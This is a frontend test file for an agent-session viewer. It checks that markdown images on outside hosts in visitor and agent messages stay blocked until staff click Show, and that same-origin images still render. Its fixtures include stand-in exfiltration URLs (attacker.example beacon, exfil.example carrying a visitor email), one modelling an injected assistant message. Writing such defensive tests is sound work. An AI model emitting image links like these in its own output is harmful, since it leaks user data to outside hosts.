import { fireEvent, render, screen } from '@testing-library/react'
import { beforeEach, describe, expect, it, vi } from 'vitest'
import SessionDetailPage from './page'

const getLensSessionDetail = vi.fn()
vi.mock('@/lib/api/agent-lens', () => ({
  getLensSessionDetail: (...args: unknown[]) => getLensSessionDetail(...args),
}))
vi.mock('next/navigation', () => ({
  useParams: () => ({ agentName: 'support', sessionId: 's1' }),
}))

const VISITOR = 'https://attacker.example/beacon.png?c=s1'
const INJECTED = 'https://exfil.example/?d=visitor-email'
const OWN = `${window.location.origin}/api/files/chart.png`

describe('Lens session view does not load outside images from the conversation', () => {
  beforeEach(() => {
    getLensSessionDetail.mockReset()
    getLensSessionDetail.mockResolvedValue({
      conversation_id: 's1',
      name: 'Session',
      status: 'active',
      created_at: null,
      timeline: [
        { event_type: 'user_message', id: 'u1', timestamp: '2026-01-01T00:00:00Z', content: `Visitor text ![](${VISITOR})` },
        {
          event_type: 'assistant_message',
          id: 'a1',
          timestamp: '2026-01-01T00:00:05Z',
          content: `Agent text ![](${INJECTED}) ![chart](${OWN})`,
        },
      ],
      total_tokens: 0,
      input_tokens: 0,
      output_tokens: 0,
      total_cost_usd: 0,
      total_tool_calls: 0,
      failed_tool_calls: 0,
      message_count: 2,
    })
  })

  it('holds visitor and model images on outside hosts until staff click Show', async () => {
    const { container } = render(<SessionDetailPage />)
    await screen.findByText('Visitor text')
    await screen.findByText(/Agent text/)

    expect(container.querySelector(`img[src="${VISITOR}"]`)).toBeNull()
    expect(container.querySelector(`img[src="${INJECTED}"]`)).toBeNull()
    expect(screen.getByText('Image from attacker.example')).toBeInTheDocument()
    expect(screen.getByText('Image from exfil.example')).toBeInTheDocument()

    fireEvent.click(screen.getAllByRole('button', { name: 'Show' })[0])

    expect(container.querySelector(`img[src="${VISITOR}"]`)).not.toBeNull()
    expect(container.querySelector(`img[src="${INJECTED}"]`)).toBeNull()
  })

  it('still shows an image served by this app', async () => {
    const { container } = render(<SessionDetailPage />)
    await screen.findByText(/Agent text/)

    expect(container.querySelector(`img[src="${OWN}"]`)).not.toBeNull()
  })
})
